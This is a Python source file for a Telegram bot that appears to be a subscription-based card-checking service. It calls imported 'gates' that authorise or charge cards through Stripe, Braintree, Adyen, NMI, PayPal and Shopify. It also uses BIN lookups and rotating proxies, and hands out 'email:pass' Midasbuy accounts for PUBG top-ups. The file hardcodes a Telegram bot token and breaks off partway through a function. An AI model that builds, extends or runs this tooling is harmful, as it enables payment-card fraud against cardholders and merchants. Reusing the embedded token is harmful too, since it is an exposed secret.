import os as _boot_os
_boot_HERE = _boot_os.path.dirname(_boot_os.path.abspath(__file__))
_boot_DATA = _boot_os.path.join(_boot_HERE, "data")
if _boot_os.path.isdir(_boot_DATA):
    _boot_os.chdir(_boot_DATA)

import requests
import telebot
from telebot import types
from gates.luma import Tele, mon3, mon2, mon1, UserAgentGenerator, get_flag_emoji, get_full_country_name, user_agent_generator, get_cached_bin_info
from gates.luma import mejorChargeChained, reload_dynamic_gateways, mejorCharge1
from gates.charge.braintree_usd_1 import braintree_1usd_with_retry as braintree_1usd_check
from gates.charge.stripe_usd_2 import stripe_2usd_check
from gates.auth.stripe_multi import mejorstripe
from gates.auth.stripe_2 import mejorstripe2
from gates.auth.stripe_3 import mejorstripe3
from gates.auth.stripe_4 import mejorstripe4
from gates.auth.stripe_5 import mejorstripe5
from gates.auth.stripe_6 import mejorstripe6
from gates.charge.stripe_donate import montanadon
from gates.auth.braintree_avs import mejorbrain
from gates.auth.braintree_vbv import braintree_vbv
from gates.midas.pubg import (midas_check, get_next_midas_account,
                        is_midas_account_available, midas_lookup_player)
from gates.auth.stripe_magazine import mejorstripe_mag
from gates.charge.nmi_lonewolf import nmi_charge
from gates.charge.adyen_picsart import adyen_charge_30 as mejoradyen
from gates.auth.braintree_paypal import bc_612_check
from gates.charge.paypal_seeds import paypal_7usd_check
from gates.shopify.shopi import (check_card_with_retry_sync, load_sites, load_proxies,
                        note_proxy_failure, note_proxy_success)
from styles import apply_premium_emojis as premium_emoji, format_bot_message, get_status_style, progress_bar
from gates.auth.stripe_3ds import stripe_3ds_check
from datetime import datetime, timedelta
import random
import string
import threading
import string
import time
import logging
import sqlite3
import os
import traceback
import json
import re
import gc
from threading import Timer
from collections import defaultdict

# ═══════════════════════════════════════════════════════════════
# DORK + GATE — خط إنتاج اكتشاف مواقع جديدة
# ═══════════════════════════════════════════════════════════════
try:
    import tools.dork as _dork_mod
    _DORK_AVAILABLE = True
except ImportError:
    _dork_mod = None
    _DORK_AVAILABLE = False

try:
    import tools.gate as _gate_mod
    _GATE_AVAILABLE = True
except ImportError:
    _gate_mod = None
    _GATE_AVAILABLE = False

USER_PROXIES_DIR = "user_proxies"
if not os.path.exists('logs'):
    os.makedirs('logs')

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler("logs/bot_activity.log", mode="a", encoding='utf-8'),
        logging.StreamHandler()
    ]
)

errors_logger = logging.getLogger('bot_errors_specific')
errors_logger.setLevel(logging.INFO)
errors_logger.handlers = []
error_file_handler = logging.FileHandler("logs/bot_errors.log", mode="a", encoding='utf-8')
error_file_handler.setFormatter(logging.Formatter('%(asctime)s - %(levelname)s - %(message)s'))
errors_logger.addHandler(error_file_handler)
errors_logger.propagate = False

main_bot_token = "5725823821:AAHZAuSOMAE3V_3sGvCEpQ9B6LtO-kkGzew"
admin_bot_token = "5725823821:AAHZAuSOMAE3V_3sGvCEpQ9B6LtO-kkGzew"
admin_id = 1296125724

CHANNEL_USERNAME = "@wtf_ugh"
CHANNEL_LINK = "https://t.me/wtf_ugh"
CHANNEL_ID = 2377425207
GROUP_USERNAME = "@wtf_ughhh"
GROUP_LINK = "https://t.me/wtf_ughhh"
GROUP_ID = 3956433132

bot = telebot.TeleBot(main_bot_token, parse_mode="HTML")
admin_bot = telebot.TeleBot(admin_bot_token, parse_mode="HTML")

active_checkers = {}
user_locks = {}
user_locks_lock = threading.Lock()
admin_panel_state = {admin_id: None}

# -- Admin multi-task helpers --
admin_checkers_list = []
admin_checkers_lock = threading.Lock()


def register_checker(user_id, checker):
    active_checkers[user_id] = checker
    if user_id == admin_id:
        with admin_checkers_lock:
            admin_checkers_list.append(checker)


def unregister_checker(user_id, checker=None):
    if user_id == admin_id:
        with admin_checkers_lock:
            try:
                admin_checkers_list.remove(checker)
            except ValueError:
                pass
            if admin_checkers_list:
                active_checkers[user_id] = admin_checkers_list[-1]
            else:
                active_checkers.pop(user_id, None)
        return
    if checker is None or active_checkers.get(user_id) is checker:
        active_checkers.pop(user_id, None)


def stop_all_admin_checkers():
    with admin_checkers_lock:
        n = len(admin_checkers_list)
        for c in list(admin_checkers_list):
            try:
                c.stop()
            except Exception:
                pass
        admin_checkers_list.clear()
    return n


def is_user_busy(user_id):
    return False if user_id == admin_id else (user_id in active_checkers)


def user_lock_acquire(user_id, lock):
    return True if user_id == admin_id else lock.acquire(blocking=False)


def user_lock_release(user_id, lock):
    if user_id == admin_id:
        return
    try:
        lock.release()
    except Exception:
        pass

start_users = set()
subscriber_count = 0

def get_bin_info(bin_number):
    try:
        headers = {'User-Agent': user_agent_generator.get_random_user_agent()}
        response = requests.get(f"https://bins.antipublic.cc/bins/{bin_number}", headers=headers, timeout=5)
        if response.status_code == 200:
            data = response.json()
            if data.get("brand") and data.get("brand") != "Unknown":
                return {
                    'bank': (data.get("bank") or "Unknown Bank").upper(),
                    'scheme': (data.get("brand") or "Unknown").upper(),
                    'type': (data.get("type") or "Unknown").upper(),
                    'level': (data.get("level") or "Unknown").upper(),
                    'country': (data.get("country_name") or "N/A").upper(),
                    'emoji': get_flag_emoji(data.get("country", "")) if data.get("country") else "🌍",
                    'vendor': data.get("brand", "Unknown").upper(),
                    'country_name': data.get("country_name", "N/A").upper(),
                    'country_flag': get_flag_emoji(data.get("country", "")) if data.get("country") else "🌍"
                }
    except: pass

    try:
        response = requests.get(f"https://lookup.binlist.net/{bin_number}", timeout=5)
        if response.status_code == 200:
            data = response.json()
            country_code = data.get('country', {}).get('alpha2', "")
            return {
                'bank': data.get('bank', {}).get('name', "Unknown Bank").upper(),
                'scheme': data.get('scheme', "Unknown").upper(),
                'type': data.get('type', "Unknown").upper(),
                'level': data.get('brand', "Unknown").upper(),
                'country': data.get('country', {}).get('name', "N/A").upper(),
                'emoji': get_flag_emoji(country_code) if country_code else "🌍",
                'vendor': data.get('scheme', "Unknown").upper(),
                'country_name': data.get('country', {}).get('name', "N/A").upper(),
                'country_flag': get_flag_emoji(country_code) if country_code else "🌍"
            }
    except: pass

    return get_default_bin_info(bin_number)

def get_default_bin_info(bin_number):
    scheme = "VISA" if bin_number.startswith('4') else \
             "MASTERCARD" if bin_number.startswith('5') else \
             "AMEX" if bin_number.startswith('3') else \
             "DISCOVER" if bin_number.startswith('6') else "UNKNOWN"
    
    return {
        'bank': "Unknown Bank",
        'scheme': scheme,
        'type': "UNKNOWN",
        'level': "UNKNOWN",
        'country': "N/A",
        'emoji': "🌍",
        'vendor': scheme,
        'country_name': "N/A",
        'country_flag': "🌍"
    }

def format_ip_display(ip):
    if not ip or ip in ('Device IP', 'Direct', 'Direct Connection'):
        return 'Direct'
    try:
        if "://" in ip:
            ip = ip.split("://")[-1]
        if "@" in ip:
            ip = ip.split("@")[-1]
        parts = ip.split('.')
        if len(parts) >= 2:
            return f"{parts[0]}.xxx.xxx.xxx.xxx"
        return ip
    except:
        return 'Proxy'

class CooldownManager:
    def __init__(self, cooldown_seconds=30):
        self.cooldown = cooldown_seconds
        self.timers = {}
    
    def can_proceed(self, user_id):
        current_time = time.time()
        if user_id in self.timers:
            if current_time - self.timers[user_id] < self.cooldown:
                return False
        self.timers[user_id] = current_time
        return True
    
    def get_remaining_time(self, user_id):
        if user_id in self.timers:
            elapsed = time.time() - self.timers[user_id]
            if elapsed < self.cooldown:
                return int(self.cooldown - elapsed)
        return 0

free_cooldown = CooldownManager(30)
free_charge_cooldown = CooldownManager(30)
free_charity_cooldown = CooldownManager(30)

def init_db():
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    
    cursor.execute('''
    CREATE TABLE IF NOT EXISTS subscriptions (
        user_id INTEGER PRIMARY KEY,
        expiry_time_mejor DATETIME
    )
    ''')
    
    cursor.execute('''
    CREATE TABLE IF NOT EXISTS subscription_codes (
        code TEXT PRIMARY KEY UNIQUE,
        duration_days INTEGER,
        duration_hours INTEGER,
        duration_minutes INTEGER,
        created_at DATETIME,
        is_redeemed BOOLEAN DEFAULT 0,
        redeemed_by_user_id INTEGER NULL
    )
    ''')

    cursor.execute('''
    CREATE TABLE IF NOT EXISTS start_users (
        user_id INTEGER PRIMARY KEY,
        username TEXT,
        start_time DATETIME
    )
    ''')

    try:
        cursor.execute("ALTER TABLE subscriptions ADD COLUMN expiry_time_mejor DATETIME")
    except sqlite3.OperationalError:
        pass
    cursor.execute('''
    CREATE TABLE IF NOT EXISTS user_settings (
        user_id INTEGER PRIMARY KEY,
        email TEXT,
        updated_at DATETIME
    )
    ''')

    cursor.execute('''
    CREATE TABLE IF NOT EXISTS user_gateway_proxies (
        user_id INTEGER,
        gateway TEXT,
        use_proxy INTEGER DEFAULT 1,
        proxies TEXT,
        updated_at DATETIME,
        PRIMARY KEY (user_id, gateway)
    )
    ''')
    for col in ("midas_openid", "midas_zoneid", "midas_region",
                "midas_currency", "midas_username", "midas_account",
                "midas_mode", "midas_product"):
        try:
            cursor.execute(f"ALTER TABLE user_settings ADD COLUMN {col} TEXT")
        except sqlite3.OperationalError:
            pass
    cursor.execute("""
    CREATE TABLE IF NOT EXISTS midas_claimed (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        account TEXT,
        result_type TEXT,
        claimed_at DATETIME
    )
    """)
    conn.commit()
    conn.close()

def add_subscription(user_id, time_delta: timedelta):
    global subscriber_count
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    
    current_time = datetime.now()
    new_expiry_dt = current_time + time_delta
    new_expiry_time_str = new_expiry_dt.strftime('%Y-%m-%d %H:%M:%S.%f')
    
    try:
        cursor.execute('''
            INSERT INTO subscriptions (user_id, expiry_time_mejor) 
            VALUES (?, ?)
            ON CONFLICT(user_id) DO UPDATE SET 
                expiry_time_mejor = ?
        ''', (user_id, new_expiry_time_str, new_expiry_time_str))
        
        conn.commit()
        update_subscriber_count()
        
        try:
            total_seconds = int(time_delta.total_seconds())
            days = total_seconds // 86400
            hours = (total_seconds % 86400) // 3600
            minutes = (total_seconds % 3600) // 60
            duration_str = f"{days} يوم, {hours} ساعة, {minutes} دقيقة"

            admin_bot.send_message(
                admin_id,
                f"🎉 New subscription activated/extended!\n"
                f"👤 User ID: {user_id}\n"
                f"⏳ New Expiry: {new_expiry_dt.strftime('%Y-%m-%d %H:%M:%S')}\n"
                f"Added Duration: {duration_str}\n"
                f"📊 Total subscribers: {subscriber_count}\n"
                f"🚪 Gateway: mejor"
            )
        except Exception as e:
            logging.error(f"Error sending subscription notification: {e}")
            
        return True
    except Exception as e:
        logging.error(f"Error in add_subscription for user {user_id}: {e}")
        return False
    finally:
        conn.close()

def get_subscription(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT expiry_time_mejor FROM subscriptions WHERE user_id = ?', (user_id,))
        result = cursor.fetchone()
        return result[0] if result else None
    except Exception as e:
        logging.error(f"Error getting subscription for user {user_id}: {e}")
        return None
    finally:
        conn.close()

def remove_subscription(user_id):
    global subscriber_count
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    try:
        cursor.execute('DELETE FROM subscriptions WHERE user_id = ?', (user_id,))
        conn.commit()
        update_subscriber_count()
    except Exception as e:
        logging.error(f"Error in remove_subscription for user {user_id}: {e}")
    finally:
        conn.close()

def update_subscriber_count():
    global subscriber_count
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    cursor.execute('SELECT COUNT(*) FROM subscriptions')
    subscriber_count = cursor.fetchone()[0]
    conn.close()

def get_start_users_count():
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    cursor.execute('SELECT COUNT(*) FROM start_users')
    count = cursor.fetchone()[0]
    conn.close()
    return count

def add_start_user(user_id, username):
    global start_users
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    cursor.execute('INSERT OR IGNORE INTO start_users (user_id) VALUES (?)', (user_id,))
    conn.commit()
    conn.close()
    start_users.add(user_id)
    try:
        admin_bot.send_message(
            admin_id,
            f"➕ New user started the bot!\n"
            f"👤 User ID: {user_id}\n"
            f"🌐 Username: @{username}"
        )
    except Exception as e:
        logging.error(f"Error sending start notification to admin: {e}")
# ==================== Per-User Settings ====================
def get_user_email(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('SELECT email FROM user_settings WHERE user_id = ?', (user_id,))
        r = cur.fetchone()
        return r[0] if r and r[0] else None
    finally:
        conn.close()

def set_user_email(user_id, email):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('''
            INSERT INTO user_settings (user_id, email, updated_at)
            VALUES (?, ?, ?)
            ON CONFLICT(user_id) DO UPDATE SET
                email = excluded.email,
                updated_at = excluded.updated_at
        ''', (user_id, email, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        conn.commit()
    finally:
        conn.close()

def clear_user_email(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('UPDATE user_settings SET email = NULL WHERE user_id = ?', (user_id,))
        conn.commit()
    finally:
        conn.close()

def get_user_midas_player(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute(
            'SELECT midas_openid, midas_zoneid, midas_region, midas_currency, '
            'midas_username, midas_product FROM user_settings WHERE user_id = ?',
            (user_id,))
        r = cur.fetchone()
        if not r or not r[0]:
            return None
        return {
            "openid": r[0],
            "zoneid": r[1] or "1",
            "server_id": r[1] or "1",
            "region": (r[2] or "eg").lower(),
            "currency": r[3] or "",
            "username": r[4] or "",
            "product": (r[5] or "60_coins_vip").lower(),
        }
    finally:
        conn.close()

def set_user_midas_player(user_id, openid, zoneid="1", region="eg",
                          currency="", username=None, product=None):
    """
    username=None → preserve existing midas_username
    username=""   → clear it
    username="X"  → set it
    product=None  → preserve existing midas_product
    product=""    → clear it
    product="30_coins_vip" → set it
    """
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('''
            INSERT INTO user_settings
                (user_id, midas_openid, midas_zoneid, midas_region,
                 midas_currency, midas_username, midas_product, updated_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            ON CONFLICT(user_id) DO UPDATE SET
                midas_openid   = excluded.midas_openid,
                midas_zoneid   = excluded.midas_zoneid,
                midas_region   = excluded.midas_region,
                midas_currency = excluded.midas_currency,
                midas_username = CASE WHEN ? IS NULL
                                      THEN user_settings.midas_username
                                      ELSE excluded.midas_username END,
                midas_product  = CASE WHEN ? IS NULL
                                      THEN user_settings.midas_product
                                      ELSE excluded.midas_product END,
                updated_at     = excluded.updated_at
        ''', (user_id, openid, zoneid, region.lower(), currency or "",
              username if username is not None else "",
              (product or "").lower() if product is not None else "",
              datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
              username, product))
        conn.commit()
    finally:
        conn.close()

# ── Midasbuy account pinning / claiming ─────────────────────
def get_user_midas_account(user_id):
    """Return pinned midas account 'email:pass' or None (auto mode)."""
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('SELECT midas_account FROM user_settings WHERE user_id = ?',
                    (user_id,))
        r = cur.fetchone()
        if r and r[0] and str(r[0]).strip():
            return str(r[0]).strip()
        return None
    finally:
        conn.close()

def set_user_midas_account(user_id, account_str=None):
    """None/'' → clear (auto mode)."""
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        val = account_str.strip() if account_str else None
        cur.execute("""
            INSERT INTO user_settings (user_id, midas_account, updated_at)
            VALUES (?, ?, ?)
            ON CONFLICT(user_id) DO UPDATE SET
                midas_account = excluded.midas_account,
                updated_at = excluded.updated_at
        """, (user_id, val, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        conn.commit()
    finally:
        conn.close()


def get_user_midas_mode(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        try:
            cur.execute('SELECT midas_mode FROM user_settings WHERE user_id = ?',
                        (user_id,))
            r = cur.fetchone()
            return (r[0] if r and r[0] else "single")
        except sqlite3.OperationalError:
            return "single"
    finally:
        conn.close()


def set_user_midas_mode(user_id, mode):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        try:
            cur.execute("ALTER TABLE user_settings ADD COLUMN midas_mode TEXT")
            conn.commit()
        except sqlite3.OperationalError:
            pass
        cur.execute("""
            INSERT INTO user_settings (user_id, midas_mode, updated_at)
            VALUES (?, ?, ?)
            ON CONFLICT(user_id) DO UPDATE SET
                midas_mode = excluded.midas_mode,
                updated_at = excluded.updated_at
        """, (user_id, mode, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        conn.commit()
    finally:
        conn.close()
def _mdset_norm_product(p: str) -> str:
    """يقبل '30' أو '30_coins_vip' أو '30_coins' ويوحّدهم."""
    p = str(p or "").lower().strip()
    if not p:
        return ""
    if p.isdigit():
        return f"{p}_coins_vip"
    if p.endswith("_coins_vip") or p.endswith("_coins"):
        return p
    return p


# ═══════════════════════════════════════════════════════════════
#  /mdset — Interactive inline UI
# ═══════════════════════════════════════════════════════════════
import html as _html

mdset_pending = {}
mdset_msg     = {}
mdset_prompt  = {}

_REGION_CURRENCY_MAP = {
    "eg": "EGP", "il": "ILS", "us": "USD", "eu": "EUR", "gb": "GBP",
    "br": "BRL", "tr": "TRY", "ru": "RUB", "th": "THB", "sg": "SGD",
    "my": "MYR", "id": "IDR", "ph": "PHP", "vn": "VND", "tw": "TWD",
    "hk": "HKD", "jp": "JPY", "kr": "KRW", "in": "INR", "pk": "PKR",
    "sa": "SAR", "ae": "AED",
}

def _currency_for_region(region):
    return _REGION_CURRENCY_MAP.get((region or "").lower(), "USD")

_MDSET_FIELDS = {
    "openid":   ("🆔", "OpenID"),
    "zoneid":   ("🧩", "ZoneID"),
    "region":   ("🌍", "Region"),
    "product":  ("📦", "Product"),
    "username": ("👤", "Player name"),
}
_MDSET_REGIONS  = ["eg", "il", "us", "gb", "eu", "sa", "ae", "tr", "br", "sg"]
_MDSET_PRODUCTS = ["30_coins_vip", "60_coins_vip"]


def _mdset_panel_text(user_id):
    p = get_user_midas_player(user_id) or {}
    region = (p.get("region") or "").lower()
    currency_auto = _currency_for_region(region) if region else "—"
    def g(k, d="—"):
        v = p.get(k)
        return _html.escape(str(v)) if v else d
    return premium_emoji(
        "🎮 <b>Midas Player Config</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 OpenID : <code>{g('openid')}</code>\n"
        f"🧩 ZoneID : <b>{g('zoneid')}</b>\n"
        f"🌍 Region : <b>{g('region')}</b>\n"
        f"💰 Currency : <b>{currency_auto}</b> <i>(auto)</i>\n"
        f"📦 Product : <b>{g('product', '60_coins_vip')}</b>\n"
        f"👤 Name : <b>{g('username', 'unknown')}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "اختر الحقل اللي عايز تعدله 👇"
    )


def _mdset_panel_markup(user_id):
    m = types.InlineKeyboardMarkup(row_width=2)
    m.add(
        types.InlineKeyboardButton("🆔 OpenID", callback_data=f"mdset:set:openid:{user_id}"),
        types.InlineKeyboardButton("🧩 ZoneID", callback_data=f"mdset:set:zoneid:{user_id}"),
    )
    m.add(
        types.InlineKeyboardButton("🌍 Region", callback_data=f"mdset:set:region:{user_id}"),
        types.InlineKeyboardButton("📦 Product", callback_data=f"mdset:set:product:{user_id}"),
    )
    m.add(
        types.InlineKeyboardButton("👤 Lookup name", callback_data=f"mdset:lookup:{user_id}"),
        types.InlineKeyboardButton("🗑️ Clear all", callback_data=f"mdset:clear:{user_id}", style="danger"),
    )
    m.add(types.InlineKeyboardButton("✅ Done", callback_data=f"mdset:done:{user_id}", style="success"))
    return m


def _mdset_quick_markup(kind, user_id):
    m = types.InlineKeyboardMarkup(row_width=3)
    vals = _MDSET_REGIONS if kind == "region" else _MDSET_PRODUCTS
    row = []
    for v in vals:
        label = v.upper() if kind == "region" else v.replace("_coins_vip", " UC")
        row.append(types.InlineKeyboardButton(
            label, callback_data=f"mdset:pick:{kind}:{v}:{user_id}"))
        if len(row) == 3:
            m.row(*row); row = []
    if row:
        m.row(*row)
    m.add(types.InlineKeyboardButton("🔙 Back", callback_data=f"mdset:panel:{user_id}"))
    return m


def _mdset_show_panel(chat_id, user_id, edit_mid=None):
    text, markup = _mdset_panel_text(user_id), _mdset_panel_markup(user_id)
    if edit_mid:
        try:
            bot.edit_message_text(text, chat_id=chat_id, message_id=edit_mid,
                                  reply_markup=markup, parse_mode='HTML')
            mdset_msg[user_id] = (chat_id, edit_mid)
            return
        except Exception:
            pass
    msg = bot.send_message(chat_id, text, reply_markup=markup, parse_mode='HTML')
    mdset_msg[user_id] = (msg.chat.id, msg.message_id)


@bot.message_handler(commands=["mdset"])
def cmd_mdset(message):
    if not check_membership(message.from_user.id, message.chat.id):
        return
    user_id = message.from_user.id
    args = message.text.split()[1:]

    if args:
        openid = args[0]
        kv = {}
        for a in args[1:]:
            if "=" in a:
                k, v = a.split("=", 1)
                kv[k.strip().lower()] = v.strip()
        existing = get_user_midas_player(user_id) or {}
        zoneid  = kv.get("zoneid")  or existing.get("zoneid")  or "1"
        region  = (kv.get("region") or existing.get("region") or "eg").lower()
        currency = _currency_for_region(region)            # ← derived, مش من اليوزر
        product = _mdset_norm_product(kv["product"]) if kv.get("product") else existing.get("product")
        set_user_midas_player(user_id, openid=openid, zoneid=zoneid, region=region,
                              currency=currency, username=None, product=product)
        try:
            name = midas_lookup_player(openid, zoneid=zoneid, region=region)
        except Exception:
            name = ""
        if name:
            set_user_midas_player(user_id, openid=openid, zoneid=zoneid,
                                  region=region, currency=currency,
                                  username=name, product=None)

    _mdset_show_panel(message.chat.id, user_id)


@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith("mdset:"))
def mdset_cb(call):
    try:
        parts = call.data.split(":")
        action = parts[1]
        user_id = int(parts[-1])
    except Exception:
        return bot.answer_callback_query(call.id, "bad data")

    if call.from_user.id != user_id:
        return bot.answer_callback_query(call.id, "❌ مش ليك", show_alert=True)

    chat_id, mid = call.message.chat.id, call.message.message_id

    if action == "panel":
        _mdset_show_panel(chat_id, user_id, edit_mid=mid)
        return bot.answer_callback_query(call.id)

    if action == "set":
        field = parts[2]
        if field in ("region", "product"):
            try:
                bot.edit_message_text(
                    f"اختر <b>{_MDSET_FIELDS[field][1]}</b> 👇",
                    chat_id=chat_id, message_id=mid,
                    reply_markup=_mdset_quick_markup(field, user_id),
                    parse_mode='HTML',
                )
            except Exception:
                pass
            return bot.answer_callback_query(call.id)

        label = _MDSET_FIELDS.get(field, ("", field))[1]
        mdset_pending[user_id] = field
        prompt = bot.send_message(
            chat_id,
            f"✏️ ابعت <b>{_html.escape(label)}</b> الجديد:",
            reply_markup=types.ForceReply(selective=True),
            parse_mode='HTML',
        )
        mdset_prompt[user_id] = (prompt.chat.id, prompt.message_id)
        return bot.answer_callback_query(call.id, f"اكتب {label}")

    if action == "pick":
        kind, value = parts[2], parts[3]
        p = get_user_midas_player(user_id) or {}
        if not p.get("openid"):
            return bot.answer_callback_query(call.id, "❗ ابدأ بـ OpenID الأول", show_alert=True)
        new_region = value if kind == "region" else (p.get("region") or "eg")
        set_user_midas_player(
            user_id, openid=p["openid"],
            zoneid=p.get("zoneid", "1"),
            region=new_region,
            currency=_currency_for_region(new_region),   # ← derives from region
            username=None,
            product=(value if kind == "product" else p.get("product")),
        )
        _mdset_show_panel(chat_id, user_id, edit_mid=mid)
        return bot.answer_callback_query(call.id, f"✅ {value}")

    if action == "lookup":
        p = get_user_midas_player(user_id) or {}
        if not p.get("openid"):
            return bot.answer_callback_query(call.id, "❗ مفيش OpenID", show_alert=True)
        bot.answer_callback_query(call.id, "🔎 searching…")
        try:
            name = midas_lookup_player(p["openid"], zoneid=p.get("zoneid", "1"),
                                       region=p.get("region", "eg"))
        except Exception:
            name = ""
        if name:
            set_user_midas_player(user_id, openid=p["openid"],
                                  zoneid=p.get("zoneid", "1"),
                                  region=p.get("region", "eg"),
                                  currency=_currency_for_region(p.get("region")),
                                  username=name, product=None)
            _mdset_show_panel(chat_id, user_id, edit_mid=mid)
            return bot.answer_callback_query(call.id, f"✅ {name}")
        return bot.answer_callback_query(call.id, "❌ name not found", show_alert=True)

    if action == "clear":
        conn = sqlite3.connect('subscriptions.db')
        cur = conn.cursor()
        try:
            cur.execute("""
                UPDATE user_settings
                   SET midas_openid=NULL, midas_zoneid=NULL, midas_region=NULL,
                       midas_currency=NULL, midas_username=NULL, midas_product=NULL
                 WHERE user_id = ?
            """, (user_id,))
            conn.commit()
        finally:
            conn.close()
        _mdset_show_panel(chat_id, user_id, edit_mid=mid)
        return bot.answer_callback_query(call.id, "🗑️ cleared")

    if action == "done":
        try:
            bot.delete_message(chat_id, mid)
        except Exception:
            pass
        return bot.answer_callback_query(call.id, "✅ done")


@bot.message_handler(func=lambda m: m.from_user.id in mdset_pending
                                    and not (m.text or "").startswith("/"),
                     content_types=['text'])
def mdset_receive(message):
    user_id = message.from_user.id
    field = mdset_pending.pop(user_id, None)
    if not field:
        return
    raw = (message.text or "").strip()
    if not raw:
        return bot.reply_to(message, "❌ قيمة فاضية")

    p = get_user_midas_player(user_id) or {}
    openid   = p.get("openid")
    zoneid   = p.get("zoneid", "1")
    region   = p.get("region", "eg")
    product  = p.get("product")
    username = None

    if   field == "openid":   openid = raw
    elif field == "zoneid":   zoneid = raw if raw.isdigit() else "1"
    elif field == "region":
        if len(raw) != 2 or not raw.isalpha():
            return bot.reply_to(message, "❌ region لازم كودين حروف (eg/il/us…)")
        region = raw.lower()
    elif field == "product":  product  = _mdset_norm_product(raw)
    elif field == "username": username = raw
    else:
        return

    # currency دايماً تتولّد من region
    set_user_midas_player(user_id, openid=openid, zoneid=zoneid, region=region,
                          currency=_currency_for_region(region),
                          username=username, product=product)

    if field == "openid":
        try:
            name = midas_lookup_player(openid, zoneid=zoneid, region=region)
        except Exception:
            name = ""
        if name:
            set_user_midas_player(user_id, openid=openid, zoneid=zoneid,
                                  region=region, currency=_currency_for_region(region),
                                  username=name, product=None)

    pr = mdset_prompt.pop(user_id, None)
    if pr:
        try: bot.delete_message(pr[0], pr[1])
        except Exception: pass
    try: bot.delete_message(message.chat.id, message.message_id)
    except Exception: pass

    loc = mdset_msg.get(user_id)
    _mdset_show_panel(loc[0] if loc else message.chat.id, user_id,
                      edit_mid=loc[1] if loc else None)
def get_user_claimed_midas(user_id):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute(
            'SELECT account, result_type, claimed_at FROM midas_claimed '
            'WHERE user_id = ? ORDER BY claimed_at DESC, id DESC',
            (user_id,))
        return cur.fetchall()
    finally:
        conn.close()


def claim_midas_account(user_id, account_str, result_type="CHARGE"):
    """Remove account from midas.txt, pin it to user, log in midas_claimed."""
    if not account_str:
        return
    try:
        from gates.midas.pubg import _remove_account
        _remove_account(account_str,
                        reason=f"claimed by user {user_id} ({result_type})")
    except Exception as e:
        logging.error(f"[mdacc] remove_account failed: {e}")
    set_user_midas_account(user_id, account_str)
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute("""
            INSERT INTO midas_claimed (user_id, account, result_type, claimed_at)
            VALUES (?, ?, ?, ?)
        """, (user_id, account_str, result_type,
              datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        conn.commit()
    finally:
        conn.close()


def get_user_proxy_setting(user_id, gateway):
    """returns (use_proxy, [proxies]) or (None, None) if not set"""
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute(
            'SELECT use_proxy, proxies FROM user_gateway_proxies WHERE user_id = ? AND gateway = ?',
            (user_id, gateway)
        )
        r = cur.fetchone()
        if not r:
            return None, None
        use_proxy = bool(r[0])
        proxies = [p.strip() for p in (r[1] or '').splitlines() if p.strip()]
        return use_proxy, proxies
    finally:
        conn.close()

def set_user_proxy_setting(user_id, gateway, use_proxy, proxies_text):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('''
            INSERT INTO user_gateway_proxies (user_id, gateway, use_proxy, proxies, updated_at)
            VALUES (?, ?, ?, ?, ?)
            ON CONFLICT(user_id, gateway) DO UPDATE SET
                use_proxy = excluded.use_proxy,
                proxies = excluded.proxies,
                updated_at = excluded.updated_at
        ''', (user_id, gateway, 1 if use_proxy else 0, proxies_text,
              datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        conn.commit()
    finally:
        conn.close()

def clear_user_proxy_setting(user_id, gateway):
    conn = sqlite3.connect('subscriptions.db')
    cur = conn.cursor()
    try:
        cur.execute('DELETE FROM user_gateway_proxies WHERE user_id = ? AND gateway = ?', (user_id, gateway))
        conn.commit()
    finally:
        conn.close()

def get_proxies_for_user(user_id, gateway, default_direct=False):
    """
    Return list of proxies to use (or empty list for direct).
    Returns:
        None  → no user setting, use global default behavior
        []    → direct connection
        [..]  → custom proxy list
    """
    use_proxy, proxies = get_user_proxy_setting(user_id, gateway)
    if use_proxy is None:
        return None  # fallback to global
    if not use_proxy:
        return []  # direct
    return proxies
def generate_unique_code(length=8):
    characters = string.ascii_uppercase + string.digits
    while True:
        code = ''.join(random.choice(characters) for i in range(length))
        conn = sqlite3.connect('subscriptions.db')
        cursor = conn.cursor()
        cursor.execute('SELECT 1 FROM subscription_codes WHERE code = ?', (code,))
        exists = cursor.fetchone()
        conn.close()
        if not exists:
            return code

def store_subscription_code(code, duration_days, duration_hours, duration_minutes):
    if not code:
        logging.error("Attempted to store empty code")
        return False
    conn = None
    try:
        conn = sqlite3.connect('subscriptions.db')
        cursor = conn.cursor()
